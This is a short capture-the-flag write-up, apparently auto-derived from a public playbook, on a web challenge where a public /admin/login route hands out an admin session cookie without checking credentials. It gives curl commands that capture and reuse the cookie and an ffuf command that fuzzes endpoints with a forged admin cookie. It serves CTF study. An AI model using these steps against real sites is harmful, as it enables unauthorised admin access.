# CTF Web - Auth & Access Control Attacks - Public Admin Login Route Cookie Seeding (EHAX 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF8873F364252008`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#public-admin-login-route-cookie-seeding-ehax-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Metadata Mayhem): Public endpoint like /admin/login sets a privileged cookie directly (for example session=adminsession) without credential checks.

## Concept

Apply the documented Public Admin Login Route Cookie Seeding (EHAX 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Public Admin Login Route Cookie Seeding (EHAX 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (Metadata Mayhem): Public endpoint like /admin/login sets a privileged cookie directly (for example session=adminsession) without credential checks.
- Public Admin Login Route Cookie Seeding (EHAX 2026)

## Tools

ffuf, curl

## Phases

### analysis: Recognize Public Admin Login Route Cookie Seeding (EHAX 2026)

(Metadata Mayhem): Public endpoint like /admin/login sets a privileged cookie directly (for example session=adminsession) without credential checks.

### exploitation: Public Admin Login Route Cookie Seeding (EHAX 2026)

Apply the documented public admin login route cookie seeding (ehax 2026) technique with challenge-specific parameters and inspect the result.

```bash
# Step 1: capture cookies from public admin-login route
curl -i -c jar.txt http://target/admin/login

# Step 2: use seeded session cookie on admin endpoints
curl -b jar.txt http://target/admin

# Step 3: authenticated endpoint discovery
ffuf -u http://target/FUZZ -w words.txt -H 'Cookie: session=adminsession' -fc 404
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#public-admin-login-route-cookie-seeding-ehax-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
